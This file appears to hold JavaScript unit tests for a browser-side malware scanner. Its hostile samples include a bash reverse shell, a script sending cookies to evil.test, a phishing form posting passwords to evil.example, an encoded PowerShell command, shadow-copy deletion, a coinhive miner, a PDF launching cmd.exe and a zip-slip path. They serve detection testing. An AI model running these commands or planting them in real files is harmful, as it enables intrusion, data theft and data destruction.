import test from 'node:test';
import assert from 'node:assert/strict';
import { scan, zipEntries, sniff } from '../public/js/scanner.js';

const enc = (s) => new TextEncoder().encode(s);
const EICAR = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';

// Builds a minimal stored (uncompressed) zip so the central-directory parser can be tested.
function zip(files) {
  const parts = [], central = [];
  let off = 0;
  for (const [name, data, fakeSize] of files) {
    const n = enc(name), d = typeof data === 'string' ? enc(data) : data;
    const lh = new DataView(new ArrayBuffer(30));
    lh.setUint32(0, 0x04034b50, true); lh.setUint32(18, d.length, true); lh.setUint32(22, fakeSize ?? d.length, true); lh.setUint16(26, n.length, true);
    parts.push(new Uint8Array(lh.buffer), n, d);
    const ch = new DataView(new ArrayBuffer(46));
    ch.setUint32(0, 0x02014b50, true); ch.setUint32(20, d.length, true); ch.setUint32(24, fakeSize ?? d.length, true); ch.setUint16(28, n.length, true); ch.setUint32(42, off, true);
    central.push(new Uint8Array(ch.buffer), n);
    off += 30 + n.length + d.length;
  }
  const cdSize = central.reduce((s, x) => s + x.length, 0);
  const end = new DataView(new ArrayBuffer(22));
  end.setUint32(0, 0x06054b50, true); end.setUint16(8, files.length, true); end.setUint16(10, files.length, true); end.setUint32(12, cdSize, true); end.setUint32(16, off, true);
  const all = [...parts, ...central, new Uint8Array(end.buffer)];
  const out = new Uint8Array(all.reduce((s, x) => s + x.length, 0));
  let p = 0; for (const x of all) { out.set(x, p); p += x.length; }
  return out;
}

test('clean files pass', async () => {
  assert.equal((await scan(enc('Привет, мир'), 'note.txt')).verdict, 'clean');
  assert.equal((await scan(new Uint8Array([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]), 'a.png')).verdict, 'clean');
  assert.equal((await scan(enc('print("hi")\nimport math'), 'a.py')).verdict, 'clean');
  assert.equal((await scan(new Uint8Array([0x4d, 0x5a, 0, 0]), 'GAME.EXE')).verdict, 'clean');
});

test('EICAR test signature is detected by hash and content', async () => {
  const r = await scan(enc(EICAR), 'eicar.com');
  assert.equal(r.verdict, 'malicious');
  assert.ok(r.threats.some((t) => t.id === 'signature'));
  assert.equal(r.threats.length, 1, 'duplicate threat names are merged');
  assert.equal((await scan(enc('prefix ' + EICAR), 'x.txt')).verdict, 'malicious');
});

test('disguised executables', async () => {
  assert.equal((await scan(new Uint8Array([0x4d, 0x5a, 1]), 'cat.jpg')).threats[0].id, 'masquerade');
  assert.equal((await scan(enc('x'), 'invoice.pdf.exe')).verdict, 'malicious');
  assert.equal((await scan(enc('x'), 'photo\u202egpj.exe')).verdict, 'malicious');
  assert.equal((await scan(enc('x'), 'run.vbs')).verdict, 'suspicious');
});

test('malicious scripts by heuristics', async () => {
  assert.equal((await scan(enc('powershell -nop -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA'), 'x.txt')).verdict, 'malicious');
  assert.equal((await scan(enc('vssadmin delete shadows /all /quiet'), 'a.bat')).verdict, 'malicious');
  assert.equal((await scan(enc('<script>new Image().src="https://evil.test/?c="+document.cookie; fetch("x")</script>'), 'p.html')).verdict, 'suspicious');
  assert.equal((await scan(enc('var m = new CoinHive.Anonymous("x"); // coinhive'), 'm.js')).verdict, 'malicious');
  assert.equal((await scan(enc('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'), 'r.sh')).verdict, 'malicious');
});

test('phishing page and SVG script', async () => {
  const html = '<html><form action="https://evil.example/steal"><input type="password" name="p"></form></html>';
  assert.equal((await scan(enc(html), 'login.html')).threats[0].id, 'phishing');
  assert.equal((await scan(enc('<svg onload="alert(1)"></svg>'), 'a.svg')).threats[0].id, 'svg-script');
});

test('zip: macro, bomb, nested double extension, zip-slip', async () => {
  assert.ok(sniff(zip([['a.txt', 'x']])) === 'zip');
  assert.deepEqual(zipEntries(zip([['a.txt', 'hi'], ['b/c.exe', 'MZ']])).map((e) => e.name), ['a.txt', 'b/c.exe']);
  assert.equal((await scan(zip([['word/vbaProject.bin', 'x']]), 'doc.docx')).verdict, 'suspicious');
  assert.equal((await scan(zip([['big.bin', 'x', 0xfffffff0]]), 'bomb.zip')).threats[0].id, 'zip-bomb');
  assert.equal((await scan(zip([['scan.pdf.exe', 'MZ']]), 'mail.zip')).verdict, 'malicious');
  assert.equal((await scan(zip([['../../etc/passwd', 'x']]), 'slip.zip')).verdict, 'malicious');
  assert.equal((await scan(zip([['GAME.EXE', 'MZ'], ['DATA.DAT', 'x']]), 'game.zip')).verdict, 'clean');
});

test('PDF launch action', async () => {
  assert.equal((await scan(enc('%PDF-1.4 /OpenAction << /S /Launch /F (cmd.exe) >>'), 'a.pdf')).verdict, 'malicious');
  assert.equal((await scan(enc('%PDF-1.4 /OpenAction 1 0 R /JavaScript (app.alert(1))'), 'a.pdf')).verdict, 'suspicious');
  assert.equal((await scan(enc('%PDF-1.4 normal document'), 'a.pdf')).verdict, 'clean');
});
